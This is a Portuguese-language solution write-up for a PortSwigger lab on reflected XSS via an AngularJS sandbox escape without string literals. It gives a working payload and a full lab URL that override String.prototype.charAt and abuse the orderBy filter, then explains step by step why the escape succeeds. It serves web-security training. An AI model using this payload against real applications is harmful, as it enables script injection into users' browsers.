# Lab 27 — Reflected XSS with AngularJS sandbox escape without strings

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-without-strings  
**Categoria:** XSS

## Objetivo
Escapar o sandbox AngularJS e executar `alert(1)` sem usar a função `$eval` e sem usar strings literais.

## Vulnerabilidade
A aplicação usa AngularJS com o sandbox ativo. `$eval` está bloqueado. Strings literais (aspas simples e duplas) são bloqueadas/escapadas. O XSS é refletido no contexto de expressão AngularJS. É necessário construir código JavaScript executável sem usar string literals, usando `toString()` para gerar strings e `String.fromCharCode()` para construir strings a partir de códigos ASCII.

## Passos para resolver
1. Confirme que o AngularJS está ativo (atributo `ng-app` no HTML)
2. Confirme que `$eval` e strings literais estão bloqueados
3. Use o filtro `orderBy` do AngularJS como vetor de execução
4. Sobrescreva `charAt` no prototype de String para burlar a análise do sandbox
5. Construa a string `x=alert(1)` usando `String.fromCharCode()` com códigos ASCII

## Payload
```
1&toString().constructor.prototype.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

**URL completa:**
```
https://[LAB-ID].web-security-academy.net/?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)%3d1
```

## Por que funciona
- `toString().constructor` acessa o construtor de String (a classe `String`)
- `.prototype.charAt=[].join` sobrescreve `charAt` com `Array.join`, quebrando a análise interna do sandbox AngularJS (que usa `charAt` para verificar expressões)
- `[1]|orderBy:` usa o filtro `orderBy` do AngularJS como vetor de execução de expressão
- `toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)` constrói a string `x=alert(1)` a partir de códigos ASCII sem usar aspas:
  - 120='x', 61='=', 97='a', 108='l', 101='e', 114='r', 116='t', 40='(', 49='1', 41=')'
- `=1` faz o `orderBy` avaliar a expressão gerada como função de ordenação
- O resultado é `x=alert(1)` sendo avaliado, que chama `alert(1)`
